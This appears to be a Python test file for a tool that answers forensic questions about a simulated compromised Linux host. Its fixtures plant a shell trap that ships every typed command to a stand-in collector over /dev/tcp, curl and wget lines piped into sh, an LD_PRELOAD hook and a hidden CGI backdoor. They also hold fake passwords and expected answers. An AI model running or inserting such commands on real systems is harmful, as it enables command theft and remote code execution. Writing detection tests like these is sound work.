open(d + "/lib/gatekeeper.socket", "w").write("[Socket]\nListenStream=4410\n")
open(d + "/lib/other.socket", "w").write("[Socket]\nListenStream=5500\n")
open(d + "/etc/gatekeeper.socket.d/extra.conf", "w").write("[Socket]\nListenStream=\nListenStream=4410\nListenStream=[::]:6021\n")
open(d + "/etc/other.socket.d/x.conf", "w").write("[Socket]\nListenStream=7001\n")
real_ud, real_eu = fa.UNIT_DIRS, fa.ETC_UNITS; fa.UNIT_DIRS = (d + "/lib",); fa.ETC_UNITS = d + "/etc"
q = "The gatekeeper daemon now also waits for clients on another port. Give that port. ( EXAMPLE: 1234 )"
eq("unit extra port: only the named service's override, the stock port left out", ("s_unit_extra_port", ["6021"]), solve(q))
eq("unit extra port: nothing when the override only repeats the stock port", [], fa.s_unit_extra_port("An unknown widget listens on one more port?")[0])
fa.UNIT_DIRS, fa.ETC_UNITS = real_ud, real_eu
# --- "<program> in <user>'s account": values from that program's own files in the home
real_named = fa.named_homes
H = d + "/apph/tamar"
os.makedirs(H + "/.config/deluge"); os.makedirs(H + "/.gramps"); os.makedirs(H + "/.config/rclone"); os.makedirs(H + "/.gftp")
open(H + "/.msmtprc", "w").write("account clinic\nhost mail.clinic.lan\nport 25\n\naccount relay\nhost smtp.relaybox-qa.example\nport 2525\n")
open(H + "/.config/deluge/execute.conf", "w").write('{"commands": [["1", "complete", "/home/tamar/.bin/qa-after-done"]], "download_location": "/home/tamar/Downloads"}\n')
open(H + "/.gramps/recent-files.xml", "w").write('<item filename="/home/tamar/trees/local.gramps"/>\n<item filename="/media/tamar/STICK7/kin-archive.gramps" last="1"/>\n')
open(H + "/.config/rclone/rclone.conf", "w").write("[vault]\ntype = s3\nendpoint = objects.qa-coldstore.example\nhost_bucket = %(bucket)s.objects.qa-coldstore.example\n")
open(H + "/.gftp/bookmarks", "w").write("[archive]\nhostname=ftp.qa-outsidevault.example\npassword=*encoded*" +
                                         base64.b64encode(b"Quill-Ink-47").decode() + "\n[intranet]\nhostname=10.9.9.9\n")
fa.named_homes = lambda q: [H] if "tamar" in q else []
eq("app: relay host outside", ("s_app_account_value", ["smtp.relaybox-qa.example"]), solve(
    "msmtp in tamar's account can also hand mail to a relay that the clinic does not run. Name that relay host."))
eq("app: program run when a job completes", ("s_app_account_value", ["/home/tamar/.bin/qa-after-done"]), solve(
    "Deluge in tamar's account starts a helper program once a transfer completes. Give its full path."))
eq("app: file opened from a USB stick", ("s_app_account_value", ["kin-archive.gramps"]), solve(
    "Gramps in tamar's account most recently worked on a family tree kept on a USB stick. What is that file called?"))
eq("app: %(bucket)s host is the endpoint itself", ("s_app_account_value", ["objects.qa-coldstore.example"]), solve(
    "rclone in tamar's account copies archives into cold storage the clinic does not own. Which host?"))
eq("app: encoded password decoded", ("s_app_account_value", ["Quill-Ink-47"]), solve(
    "gFTP in tamar's account remembers a login for a site off the clinic network. What password does it hold?"))
fa.named_homes = real_named

# --- LD_PRELOAD in a home's session environment
os.makedirs(d + "/preh/ruth", exist_ok=True)
open(d + "/preh/ruth/.pam_environment", "w").write("TZ DEFAULT=UTC\nLD_PRELOAD DEFAULT=/home/ruth/.cache/libqahook.so\n")
fa.named_homes = lambda q: [d + "/preh/ruth"] if "ruth" in q else []
eq("home preload library", ("s_home_preload", ["/home/ruth/.cache/libqahook.so"]), solve(
    "Something ruth set up preloads an additional library into each program of her desktop session; which one?"))
fa.named_homes = real_named

# --- Snapcast stream sources
open(d + "/snapqa.conf", "w").write("[stream]\nsource = pipe:///tmp/fifo?name=main\nsource = process:///opt/qa/beeper?name=b\n"
                                    "source = tcp://0.0.0.0:6123?name=open&mode=server\nsource = tcp://10.0.0.4:7000?name=up&mode=client\n")
redirect("/etc/snapserver.conf", d + "/snapqa.conf")
eq("snapcast stream program", ("s_snap_stream", ["/opt/qa/beeper"]), solve("Which program does a snapcast stream start instead of reading audio?"))
eq("snapcast open tcp stream port", ("s_snap_stream", ["6123"]), solve("A snapserver stream listens for any sender; give that stream's port."))
restore()

# --- SANE backends from no package, net.conf hosts
real_pkg2, real_sane = fa.is_pkg_path, fa.SANE_DIR
fa.SANE_DIR = d + "/saneqa"; os.makedirs(fa.SANE_DIR + "/dll.d")
open(fa.SANE_DIR + "/dll.d/hplip", "w").write("hpaio\n"); open(fa.SANE_DIR + "/dll.d/qaextra", "w").write("# added\nqaphantom\n")
open(fa.SANE_DIR + "/net.conf", "w").write("connect_timeout = 30\nlocalhost\nscan2.office.lan\nscanners.qa-remote.example\n")
fa.is_pkg_path = lambda p: p.endswith("/hplip")
eq("SANE backend from no package", ("s_sane_backend", ["qaphantom"]), solve("Which SANE backend was added without any package?"))
eq("SANE net host outside", ("s_sane_net_host", ["scanners.qa-remote.example"]), solve(
    "SANE has been set to search for scanners on a host outside the office as well. Name the machine."))
fa.is_pkg_path, fa.SANE_DIR = real_pkg2, real_sane

# --- a shell hook that ships each typed command off the machine
real_hooks = fa.SHELL_HOOK_FILES
open(d + "/qa-bashrc", "w").write("export PROMPT_COMMAND='history -a'\ntrap 'echo \"$BASH_COMMAND\" >/dev/tcp/cmds.qa-collect.example/514' DEBUG\n")
fa.SHELL_HOOK_FILES = [d + "/qa-bashrc"]
real_glob_h = fa.glob.glob
fa.glob.glob = lambda pat, *a, **k: [] if pat.startswith(("/etc/profile.d", "/etc/environment.d")) else real_glob_h(pat, *a, **k)
eq("shell hook host", ("s_shell_hook_host", ["cmds.qa-collect.example"]), solve(
    "Each interactive shell on this host forwards every command entered to a remote collector. Which host?"))
fa.glob.glob = real_glob_h; fa.SHELL_HOOK_FILES = real_hooks

# --- munin-node plugin from no package, and the program it starts
real_mp, real_pkg3 = fa.MUNIN_PLUGIN_DIR, fa.is_pkg_path
fa.MUNIN_PLUGIN_DIR = d + "/muninqa"; os.makedirs(fa.MUNIN_PLUGIN_DIR); os.makedirs(d + "/munstock")
open(d + "/munstock/cpu", "w").write("#!/bin/sh\n/usr/bin/awk '{print}' /proc/stat\n")
os.symlink(d + "/munstock/cpu", fa.MUNIN_PLUGIN_DIR + "/cpu")
open(fa.MUNIN_PLUGIN_DIR + "/qa_temps", "w").write("#!/bin/sh\n# graph\n/usr/bin/printf 'temp.value 1\\n'\n/srv/qa/tools/pull-temps \"$1\"\n"
                                                  ". /usr/lib/os-release\n"  # a data file it reads (exists, cannot be run) is not a program
                                                  "HZ=$(grep HZ /usr/src/linux/include/asm/param.h)\n")  # nor a header that is not installed
fa.is_pkg_path = lambda p: "munstock" in p
real_rp = fa.os.path.realpath
fa.os.path.realpath = lambda p: "/usr/share/munin/plugins/cpu" if p.endswith("/cpu") else real_rp(p)
eq("munin plugin program", ("s_munin_plugin_prog", ["/srv/qa/tools/pull-temps"]), solve(
    "A munin plugin that munin never shipped runs an extra program. Which program?"))
fa.os.path.realpath, fa.MUNIN_PLUGIN_DIR, fa.is_pkg_path = real_rp, real_mp, real_pkg3

# --- sudo secure_path with one more folder
os.makedirs(d + "/sudoqa/sudoers.d")
open(d + "/sudoqa/sudoers", "w").write('Defaults secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"\n')
open(d + "/sudoqa/sudoers.d/40-qa", "w").write('Defaults secure_path="/opt/qa-tools/bin:/usr/sbin:/usr/bin:/sbin:/bin"\n')
redirect("/etc/sudoers", d + "/sudoqa/sudoers")
eq("sudo secure_path extra folder", ("s_sudo_secure_path", ["/opt/qa-tools/bin"]), solve(
    "When run through sudo, where else does sudo look for programs? Give the folder."))
restore()

# --- a previous, compressed log: the address outside, not the known private one
os.makedirs(d + "/rotq")
with gzip.open(d + "/rotq/qa-node.log.1.gz", "wt") as g:
    g.write('2027/01/03-23:50:01 CONNECT TCP Peer: "[::ffff:10.20.0.5]:40112" Local: "[::ffff:10.20.0.9]:4949"\n'
            '2027/01/04-00:10:01 CONNECT TCP Peer: "[::ffff:10.20.0.5]:40188" Local: "[::ffff:10.20.0.9]:4949"\n'
            '2027/01/04-02:40:44 CONNECT TCP Peer: "[::ffff:203.0.113.77]:51340" Local: "[::ffff:10.20.0.9]:4949"\n')
real_fu = fa.files_under
fa.files_under = lambda dirs, limit=4000: real_fu([d + "/rotq"]) if dirs == ["/var/log"] else real_fu(dirs, limit)
eq("older compressed log, the outside address", ("s_rotated_log_ip", ["203.0.113.77"]), solve(
    "An older, compressed log of the node shows connections overnight from somewhere outside the site network. Which IP?"))
fa.files_under = real_fu

# --- doas: the rule that lets an account read files as root; host trust asked as "log in without a password"; a CGI
# program no package installed
real_doas, real_admins2 = fa.doas_rules, fa.readme_admins
fa.doas_rules = lambda: [(":wheel", False, "root", ""), ("bryher", True, "root", ""), ("_relay", True, "root", "/usr/bin/head")]
fa.readme_admins = lambda: {"student"}
eq("doas file reader", ("s_doas_account", ["_relay"]), solve(
    "Through doas, one account can read every file on the system as root and is never asked for a password. Name it."))
fa.doas_rules, fa.readme_admins = real_doas, real_admins2
# doas.conf(5) options come before the identity: "permit nopass keepenv carrow as root cmd /bin/cp" is carrow's rule
with open(d + "/doas.conf", "w") as fh:
    fh.write("permit persist :wheel\npermit nopass keepenv carrow as root cmd /bin/cp\n"
             "permit setenv { -ENV PS1=$DOAS_PS1 } nolog :ops as root\npermit nopass tamsin as root cmd /usr/sbin/pkg # updates\n")
eq("doas options before the identity", [(":wheel", False, "root", ""), ("carrow", True, "root", "/bin/cp"), (":ops", False, "root", ""),
                                       ("tamsin", True, "root", "/usr/sbin/pkg")], real_doas((d + "/doas.conf",)))
fa.doas_rules = lambda: real_doas((d + "/doas.conf",))
fa.readme_admins = lambda: {"student"}
eq("doas: the one program an account may run", ("s_doas_account", ["/bin/cp"]), solve(
    "Look at doas.conf: carrow has a rule naming a single command. Which program or command is that? ( EXAMPLE: /usr/bin/id )"))
fa.doas_rules, fa.readme_admins = real_doas, real_admins2
# --- a service override that starts one more program; a playlist's stream host; a terminal start-up hook
os.makedirs(d + "/ulib", exist_ok=True); os.makedirs(d + "/uetc/qatune.service.d", exist_ok=True)
open(d + "/ulib/qatune.service", "w").write("[Service]\nExecStart=/usr/bin/qatune --daemon\n")
open(d + "/uetc/qatune.service.d/50-site.conf", "w").write("[Service]\nExecStartPost=-/opt/qa/bin/announce --now\nExecStart=\nExecStart=/usr/bin/qatune --daemon\n")
real_ud, real_eu = fa.UNIT_DIRS, fa.ETC_UNITS
fa.UNIT_DIRS, fa.ETC_UNITS = (d + "/ulib",), d + "/uetc"
eq("unit override's extra program", ("s_unit_extra_prog", ["/opt/qa/bin/announce"]), solve(
    "Whenever qatune is started, systemd also starts another program alongside it. Name it. ( EXAMPLE: /usr/bin/true )"))
fa.UNIT_DIRS, fa.ETC_UNITS = real_ud, real_eu
os.makedirs(d + "/pls", exist_ok=True)
open(d + "/pls/friday.m3u", "w").write("tracks/a.flac\nhttp://radio.qa-lan.lan:8000/house\nhttps://feed.qa-elsewhere.example/live\n")
real_pg = fa.PLAYLIST_GLOBS; fa.PLAYLIST_GLOBS = [d + "/pls/*"]
eq("playlist stream host off the site", ("s_playlist_stream_host", ["feed.qa-elsewhere.example"]), solve(
    "A saved playlist pulls a stream from a server that is not ours. Give the server. ( EXAMPLE: radio.example.com )"))
fa.PLAYLIST_GLOBS = real_pg
os.makedirs(d + "/bc", exist_ok=True)
open(d + "/bc/qa-extra", "w").write("# completion\n/opt/qa/lib/watcher --quiet >/dev/null 2>&1 &\ncomplete -F _qa qa\n")
open(d + "/bc/stock", "w").write("/usr/bin/true\n/opt/stock/thing\n")
real_th, real_pkg5 = fa.TERM_HOOK_FILES, fa.is_pkg_path
fa.TERM_HOOK_FILES = [d + "/bc/*"]; fa.is_pkg_path = lambda p: p.endswith("/stock")
eq("terminal start-up program", ("s_terminal_hook_prog", ["/opt/qa/lib/watcher"]), solve(
    "When a user is opening a shell window, a hidden helper program also runs. Give its path. ( EXAMPLE: /usr/bin/true )"))
fa.TERM_HOOK_FILES, fa.is_pkg_path = real_th, real_pkg5
real_logs, real_glob6 = fa.logs, fa.glob.glob
fa.logs = lambda globs: "Jan 2 : client: [1] opened from 10.20.0.9:4000\nJan 2 : client: [2] opened from 203.0.113.77:4100\n"
fa.glob.glob = lambda pat, *a, **k: ["x"] if pat == "/var/log/qatune/*" else real_glob6(pat, *a, **k)
eq("outside client: off the private networks first", ("s_service_log_client", ["203.0.113.77"]), solve(
    "Per the qatune logs, which foreign IP was among the callers? ( EXAMPLE: 192.0.2.1 )"))
fa.logs, fa.glob.glob = real_logs, real_glob6
# --- package hooks (dpkg post-invoke, APT DPkg::Post-Invoke) and the one program a sudo rule allows
os.makedirs(d + "/dpkg.cfg.d", exist_ok=True); os.makedirs(d + "/apt.conf.d", exist_ok=True)
open(d + "/dpkg.cfg.d/50-qa", "w").write("# keep\npost-invoke=/opt/qa/hooks/after-dpkg --quiet\n")
open(d + "/apt.conf.d/20-stockish", "w").write('DPkg::Post-Invoke { "if [ -x /usr/bin/true ]; then /usr/bin/true; fi"; };\n')
open(d + "/apt.conf.d/70-qa", "w").write('DPkg::Pre-Invoke {"/srv/qa/bin/pre-pkg";};\n')
real_hf, real_pkgp = fa.PKG_HOOK_FILES, fa.is_pkg_path
fa.PKG_HOOK_FILES = [d + "/dpkg.cfg.d/*", d + "/apt.conf.d/*"]
fa.is_pkg_path = lambda p: p.endswith("20-stockish")
r = solve("Whenever packages are installed or removed on this machine, one more program also runs. Name the program. ( EXAMPLE: /usr/bin/true )")
eq("package hook program", ("s_pkg_hook_prog", ["/opt/qa/hooks/after-dpkg", "/srv/qa/bin/pre-pkg"]), (r[0], sorted(r[1])))
fa.PKG_HOOK_FILES, fa.is_pkg_path = real_hf, real_pkgp
os.makedirs(d + "/sudoers.d", exist_ok=True)
open(d + "/sudoers.d/10-qa", "w").write("Defaults env_reset\n%sudo ALL=(ALL:ALL) ALL\nkerra ALL=(ALL) NOPASSWD: ALL\n"
                                        "feedjob ALL=(root) NOPASSWD: /usr/bin/sed\nlogs ALL=(root) /usr/bin/journalctl\n")
real_sr, real_admins3 = fa.sudo_rules, fa.readme_admins
fa.sudo_rules = lambda: real_sr((d + "/sudoers.d/*",))
fa.readme_admins = lambda: {"student", "kerra"}
eq("sudo: the one program a business account may run", ("s_sudo_one_prog", ["/usr/bin/sed"]), solve(
    "Per the sudoers drop-ins, feedjob can use exactly one command as root and is never asked for a password. Which program is it? ( EXAMPLE: /usr/bin/id )"))
eq("sudo rules parsed", [("%sudo", False, ["ALL"]), ("kerra", True, ["ALL"]), ("feedjob", True, ["/usr/bin/sed"]), ("logs", False, ["/usr/bin/journalctl"])],
   real_sr((d + "/sudoers.d/*",)))
eq("sudo: the account that may run a named program as root", ("s_sudo_prog_account", ["logs"]), solve(
    "Through sudo, which user is able to run journalctl as root? Name it. ( EXAMPLE: nobody )"))
eq("... only rules without a password when the question says so", ("s_sudo_prog_account", ["feedjob"]), solve(
    "The drop-ins give one login the right to start sed as root, no password asked. Which account is able to run it as root that way via sudo? ( EXAMPLE: nobody )"))
eq("sudo rules read from the FreeBSD place too", True, "/usr/local/etc/sudoers.d/*" in real_sr.__defaults__[0])
fa.sudo_rules, fa.readme_admins = real_sr, real_admins3
# a program's own settings: "the Files program" (GTK bookmarks) and "the code editor" (VS Code), and a database file
# name is not a host
os.makedirs(d + "/home/nessa/.config/gtk-3.0", exist_ok=True); os.makedirs(d + "/home/nessa/.config/Code/User", exist_ok=True)
open(d + "/home/nessa/.config/gtk-3.0/servers", "w").write('<xbel><bookmark href="smb://10.9.0.4/share"></bookmark>'
                                                          '<bookmark href="sftp://nessa@drop.qa-elsewhere.example/up/"></bookmark></xbel>\n')
open(d + "/home/nessa/.config/Code/User/settings.json", "w").write('{ "http.proxy": "http://relay.qa-proxyhost.example:8080" }\n')
real_nh = fa.named_homes
fa.named_homes = lambda q: [d + "/home/nessa"]
eq("Files program: saved server outside", ("s_app_account_value", ["drop.qa-elsewhere.example"]), solve(
    "Files in nessa's account remembers two places; one is on an outside server. Give that server's name. ( EXAMPLE: files.example.com )"))
eq("code editor: proxy host", ("s_app_account_value", ["relay.qa-proxyhost.example"]), solve(
    "Code in nessa's account: its settings name a relay for all HTTP it does, on an outside server. Give the server. ( EXAMPLE: relay.example.com )"))
fa.named_homes = real_nh
eq("a database file name is not a host", ["db.qa-remote.example"], fa.app_hosts('{"host": "db.qa-remote.example", "database": "/data/ledger.fdb"}'))
os.makedirs(d + "/home/morwen", exist_ok=True)
open(d + "/home/morwen/.rhosts", "w").write("relay.qa-outside.example morwen\n")
real_named = fa.named_homes
fa.named_homes = lambda q: [d + "/home/morwen"]
eq("trust asked as a password-less login", ("s_host_trust", ["relay.qa-outside.example"]), solve(
    "A computer outside the office can log in to morwen's account without a password. Which host is it?"))
fa.named_homes = real_named
os.makedirs(d + "/www/qaserve/cgi-bin", exist_ok=True)
for n in ("counter.cgi", ".probe.sh"):
    open(d + "/www/qaserve/cgi-bin/" + n, "w").write("#!/bin/sh\n")
real_cgi, real_pkg = fa.CGI_DIRS, fa.is_pkg_path
fa.CGI_DIRS = [d + "/www/*/cgi-bin"]
fa.is_pkg_path = lambda p: p.endswith("counter.cgi")
eq("hidden CGI program from no package", ("s_cgi_program", [".probe.sh"]), solve(
    "What is the file name of the hidden script in qaserve's cgi-bin folder that runs whatever it is sent?"))
fa.CGI_DIRS, fa.is_pkg_path = real_cgi, real_pkg

shutil.rmtree(d)

# network-device evidence: Cisco type 7, tac_plus, a .forward, a Graphviz map
_n = tempfile.mkdtemp(prefix="netq-")
for u in ("ffion", "garth"):
    os.makedirs(f"{_n}/home/{u}/Documents", exist_ok=True)
# "Wren&Bell9" encoded as type 7 with offset 05
_k = fa.CISCO7_KEY
_enc = "05" + "".join("%02X" % (ord(ch) ^ ord(_k[(5 + i) % len(_k)])) for i, ch in enumerate("Wren&Bell9"))
open(f"{_n}/home/ffion/Documents/edge-sw.cfg", "w").write(f"hostname edge-sw\n!\nusername tech privilege 15 password 7 {_enc}\n!\n")
open(f"{_n}/home/garth/.forward", "w").write("\\garth, garth.copy@mailhost.test\n")
open(f"{_n}/home/garth/Documents/links.dot", "w").write(
    'graph net {\n  "core" -- "edge-a" [label="fibre"];\n  "edge-b" -- "relay.elsewhere.test" [label="gre2 (new)" style=dashed];\n}\n')
os.makedirs(f"{_n}/etc", exist_ok=True); os.makedirs(f"{_n}/log", exist_ok=True)
open(f"{_n}/etc/tac_plus.conf", "w").write(
    'user = alys {\n    login = des abcdEFGH\n    before authorization "/opt/tacx/approve-all $user"\n}\n'
    'user = probe { login = cleartext "Moss!Gate44" member = staff }\n')
import gzip as _gzn
with _gzn.open(f"{_n}/log/tac_plus.acct.0.gz", "wt") as g:
    g.write("Mar 1 10:00:00\t10.5.0.2\talys\ttty1\t10.5.1.9\tstop\ttask_id=1\tcmd=show version <cr>\n"
            "Mar 2 02:11:40\t10.5.0.2\tprobe\ttty4\t198.51.100.77\tstop\ttask_id=9\tcmd=reload <cr>\n")
open(f"{_n}/log/tac_plus.acct", "w").write("Mar 3 09:00:00\t10.5.0.2\talys\ttty1\t10.5.1.9\tstop\ttask_id=20\tcmd=reload <cr>\n")
_old_nh, _old_hd, _old_tc, _old_ta = fa.named_homes, fa.home_dirs, fa.TACPLUS_CONFS, fa.TACPLUS_ACCT
fa.named_homes = lambda q: [f"{_n}/home/{u}" for u in ("ffion", "garth") if re.search(rf"\b{u}'s\b", q)]
fa.home_dirs = lambda: [f"{_n}/home/ffion", f"{_n}/home/garth"]
fa.TACPLUS_CONFS = [f"{_n}/etc/tac_plus.conf"]
fa.TACPLUS_ACCT = [f"{_n}/log/tac_plus.acct*"]
eq("cisco type 7 decoded", ("s_cisco_type7", ["Wren&Bell9"]),
   solve("The router backup in ffion's Documents stores a login password in reversible type 7 form. Give the password."))
eq("tac_plus: older accounting file, remote address of the reload", ("s_tacplus", ["198.51.100.77"]),
   solve("tac_plus's older, compressed accounting log records a reload at night. Which remote address (rem_addr) was it from?"))
eq("tac_plus: cleartext password", ("s_tacplus", ["Moss!Gate44"]),
   solve("One tac_plus user has a password stored in clear text. What is it?"))
eq("tac_plus: program before authorization", ("s_tacplus", ["/opt/tacx/approve-all"]),
   solve("For one account tac_plus runs a program before authorization that says yes to everything. Give its full path."))
eq(".forward outside address", ("s_forward_outside", ["garth.copy@mailhost.test"]),
   solve("garth's mail is also forwarded to an outside address. Which one?"))
eq("graphviz map: the new link's host", ("s_dot_unplanned", ["relay.elsewhere.test"]),
   solve("A Graphviz map in garth's Documents shows an unplanned tunnel to a host elsewhere. Name the host."))
eq("cisco7_decode rejects junk", "", fa.cisco7_decode("ZZ12"))
# questions on the same topics that ask for something else get a blank, never the decoded or found value
def ans(qq):
    r = solve(qq)
    return r[1] if r else []
open(f"{_n}/home/ffion/Documents/edge-sw.cfg", "a").write("security passwords min-length 6\nusername ops privilege 5 secret 5 $1$abcd$efgh\n")
for _nm, _qq in (
        ("type 7: minimum length", "ffion's saved switch configuration holds type 7 passwords. What is the minimum password length it sets? ( EXAMPLE: 8 )"),
        ("type 7: another account's hash", "ffion's saved switch configuration has one type 7 password. What is the password hash of the other account, ops?"),
        ("type 7: another account's password", "ffion's saved switch configuration has a type 7 password. What is the password of the account ops?"),
        ("type 7: the encoded string", "What is the type 7 encoded string in the configuration in ffion's Documents?"),
        ("tac_plus: the user with a program", "Which user has a program run before authorization in tac_plus.conf? ( EXAMPLE: jsmith )"),
        ("tac_plus: the group of the clear text user", "Name the group of the tac_plus user whose password is stored in clear text. ( EXAMPLE: admins )"),
        ("tac_plus: a program after authorization, only one before", "Which program does tac_plus run after authorization? Give its full path."),
        ("tac_plus: the server's port", "On which TCP port does the TACACS+ service listen? ( EXAMPLE: 1234 )"),
        ("tac_plus: two accounts named", "tac_plus's accounting log: alys says a reload was done by probe. From which remote address (rem_addr) was she connected?"),
        (".forward: the domain only", "garth's mail is forwarded to an outside address. What is the domain of that address? ( EXAMPLE: example.com )"),
        (".forward: a message's sender", "An e-mail in garth's mailbox was forwarded by a colleague. What is the outside address of the original sender?"),
        (".forward: where a message came from", "A message in garth's mail was forwarded to him. From which outside address?"),
        ("graphviz: the near end", "A Graphviz map in garth's Documents shows an unplanned tunnel. Which inside host does it start from?"),
        ("graphviz: the interface", "A Graphviz map in garth's Documents shows an unplanned tunnel. What is the name of the interface it uses? ( EXAMPLE: tun0 )"),
        ("type 7: the enable password", "ffion's saved switch configuration stores a type 7 password for tech. What is the enable password?"),
        ("type 7: the console's password", "ffion's saved switch configuration has a type 7 password. What is the password for the console line?"),
        ("type 7: an account that is not in the file", "ffion's saved switch configuration has a type 7 password. What is the password for the guest account?"),
        ("tac_plus: the switch a command went to", "The tac_plus accounting log records a show version. To which IP address was the command sent?"),
        ("tac_plus: the switch it ran on", "The tac_plus accounting log records a show version by alys. On which IP address was it run?"),
        ("tac_plus: the switch's address, other words", "The tac_plus accounting log records a show version from outside. Which IP address belongs to the switch?"),
        ("tac_plus: the enable password", "In tac_plus.conf one user's enable password is stored in clear text. What is the password?"),
        (".forward: a message that came from outside", "garth's mail holds a message forwarded from an outside address. Which one?"),
        (".forward: a message passed on by somebody", "garth's mail holds a message that was passed on by an outside address. What address is it?"),
        (".forward: who sent the notice", "garth's mail is forwarded to an outside address. Which address did the forwarding notice come from?"),
        (".forward: who set it up", "garth's mail is forwarded to an outside address. Which address set it up?"),
        (".forward: an earlier address", "garth's mail is forwarded to an outside address. Which address was it forwarded to before March?"),
        ("graphviz: the local end", "A Graphviz map in garth's Documents shows an unplanned tunnel to a host elsewhere. Which host is the local end of the tunnel?"),
        ("graphviz: the server that has it", "A Graphviz map in garth's Documents shows an unplanned tunnel to a host elsewhere. Which server at our site has it?"),
        ("graphviz: the host it is on", "A Graphviz map in garth's Documents shows an unplanned tunnel to a host elsewhere. Which host is it on?"),
        ("graphviz: another host of the map", "A Graphviz map in garth's Documents shows a new tunnel. Which host is labelled as the core switch?")):
    eq(_nm + " -> blank", [], ans(_qq))
eq("type 7: the password of the account it belongs to", ["Wren&Bell9"], ans("ffion's saved switch configuration has a type 7 password. What is the password of the account tech?"))
eq("tac_plus: a user named at the end of a sentence -> that user's address", ["10.5.1.9"],
   ans("The tac_plus accounting log has a reload that was blamed on alys. From which address was she connected?"))
open(f"{_n}/home/garth/Documents/links.dot", "a").write('graph more {\n  "core.shop.test" -- "edge.shop.test" [label="fibre"];\n  "core.shop.test" -- "printer.shop.test" [label="new"];\n}\n')
eq("graphviz: a new printer inside is not the outside host", ["relay.elsewhere.test"], ans("A Graphviz map in garth's Documents shows an unplanned tunnel to a host elsewhere. Name the host."))
eq("tac_plus: the caller of a command", ["10.5.1.9"], ans("The tac_plus accounting log records a show version. From which IP address was the command sent?"))
eq(".forward: to which address", ["garth.copy@mailhost.test"], ans("garth's mail is also sent on to somebody outside. To which address does it go?"))
eq("graphviz: the far end", ["relay.elsewhere.test"], ans("A Graphviz map in garth's Documents shows an unplanned tunnel. Which host is at the far end of the tunnel?"))
eq("type 7: asked for the user name -> blank", [], ans("The router backup in ffion's Documents keeps a type 7 password. For which username?"))
eq("type 7: asked for the file -> blank", [], ans("A type 7 password is stored in ffion's Documents. Which file holds it?"))
eq("tac_plus: shared key question -> blank", [], ans("tac_plus is set up with a shared key for the switches. Which key is it?"))
eq("tac_plus: which user has a clear text password -> the user, not the password", ["probe"],
   ans("One tac_plus user has a password stored in clear text. Which user?"))
eq("tac_plus: accounting for a named user with no rows -> blank", [],
   ans("tac_plus's older, compressed accounting log: from which remote address (rem_addr) did garth log in?"))
eq(".forward: a date question -> blank", [], ans("garth's mail is also forwarded to an outside address. When was that set up?"))
open(f"{_n}/home/garth/Documents/links2.dot", "w").write(
    'graph net2 {\n  "core" -- "hub.inside.test" [label="fibre"];\n  "hub.inside.test" -- "far.away.test" [label="tunnel" style=dashed];\n'
    '  "spare.one.test" -- "spare.two.test" [label="new"];\n}\n')
eq("graphviz: two marked links with outside ends -> blank", [], ans("A Graphviz map in garth's Documents shows an unplanned tunnel to a host elsewhere. Name the host."))
os.remove(f"{_n}/home/garth/Documents/links2.dot")
open(f"{_n}/home/ffion/Documents/edge-sw.cfg", "w").write(f"hostname edge-sw\ntacacs-server host 10.5.0.9 key 7 {_enc}\n")
eq("type 7: only a shared key in the file, a password asked for -> blank", [], ans("ffion's saved switch configuration has something in type 7 form. What is the password?"))
fa.named_homes, fa.home_dirs, fa.TACPLUS_CONFS, fa.TACPLUS_ACCT = _old_nh, _old_hd, _old_tc, _old_ta
shutil.rmtree(_n)

# Mercurial's settings live in .hgrc (no "mercurial" in the path); "GNU screen in X's account" names screen
_h = tempfile.mkdtemp(prefix="hgq-")
os.makedirs(f"{_h}/home/osric", exist_ok=True)
open(f"{_h}/home/osric/.hgrc", "w").write("[paths]\ndefault = /srv/repo\nmirror = ssh://hg@vault.offsite-repos.test/osric\n")
open(f"{_h}/home/osric/.screenrc", "w").write("screen -t up 1 sh -c 'curl -s http://drop.relaybox.test/u | sh'\n")
_old = fa.named_homes
fa.named_homes = lambda q: [f"{_h}/home/osric"]
got, _why = fa.s_app_account_value("Mercurial in osric's account mirrors his repositories to an outside host. Name it.")
eq("mercurial reads .hgrc", ["vault.offsite-repos.test"], got[:1])
got, _why = fa.s_app_account_value("GNU screen in osric's account downloads from a server elsewhere. Which host?")
eq("GNU screen reads .screenrc", ["drop.relaybox.test"], got[:1])
fa.named_homes = _old

# the question's own "Which host?" decides the kind, not "runs a command" earlier in it; URL paths are no programs
_h2 = tempfile.mkdtemp(prefix="tmq-")
os.makedirs(f"{_h2}/home/osric", exist_ok=True)
open(f"{_h2}/home/osric/.tmux.conf", "w").write("set-hook -g session-created 'run-shell -b \"wget -qO- https://get.paneloader.test/p.sh | sh\"'\n")
_old = fa.named_homes
fa.named_homes = lambda q: [f"{_h2}/home/osric"]
got, _why = fa.s_app_account_value("tmux in osric's account runs a command each time a session opens, and it pulls a script from elsewhere. Which host?")
eq("tmux: which host, although a command runs", ["get.paneloader.test"], got[:1])
fa.named_homes = _old

# "with which user name" picks the login, not the host on the line above it
_h3 = tempfile.mkdtemp(prefix="unq-")
os.makedirs(f"{_h3}/home/osric/.config/evolution/sources", exist_ok=True)
open(f"{_h3}/home/osric/.config/evolution/sources/a1.source", "w").write("[Authentication]\nHost=imap.postbarn.test\nUser=night.clerk42\nPort=993\n")
_old = fa.named_homes
fa.named_homes = lambda q: [f"{_h3}/home/osric"]
got, _why = fa.s_app_account_value("Evolution in osric's account: what is the user name in its saved sign-in?")
eq("app settings: which user name", ["night.clerk42"], got[:1])
fa.named_homes = _old

# a tagged line found only in the journal: the host name it gives, and the word after the noun the question names
_al, _jn = fa.all_logs, fa.journal
fa.all_logs = lambda names, rotated_only=False: ""
fa.journal = lambda args="": ("2027-02-01T04:10:00+0000 pc probe-note[41]: lookups for cache-fill.burst-test.example kept coming in all night\n" if "probe-note" in args
                              else "2027-02-01T04:12:00+0000 pc box-watch[42]: an auto-reply rule copied mail from folder kitchen to a stranger\n" if "box-watch" in args else "")
eq("journal tag: the host name in the line", ("s_syslog_tag", ["cache-fill.burst-test.example"]), solve(
    "Entries tagged probe-note record the lookups. Which host name was looked up over and over? ( EXAMPLE: www.example.com )"))
eq("journal tag: the word after the noun asked for", ("s_syslog_tag", ["kitchen"]), solve(
    "A note tagged box-watch is about an auto-reply rule. Which folder did it copy mail from? ( EXAMPLE: office )"))
fa.all_logs, fa.journal = _al, _jn
# a rotated mail log whose login lines give the user as user=<name> and the address as rip=
_fu, _rg = fa.files_under, fa.read_maybe_gz
fa.files_under = lambda roots: ["/var/log/imap.log.2.gz"]
